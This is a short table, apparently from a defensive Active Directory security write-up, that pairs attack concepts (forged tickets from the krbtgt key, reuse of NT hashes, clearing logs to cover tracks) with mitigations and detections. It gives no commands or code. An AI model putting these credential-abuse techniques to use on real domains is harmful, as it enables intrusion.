| krbtgt key enables forged tickets | T8, T9, T10 | krbtgt double rotation; detect impossible lifetimes |
| NT hash is a reusable credential | T12 | Reduce NTLM; LAPS; rotate exposed accounts |
| Noisy "cover your tracks" | T11 | Alert on 1102 — the scrub is louder than the crime |
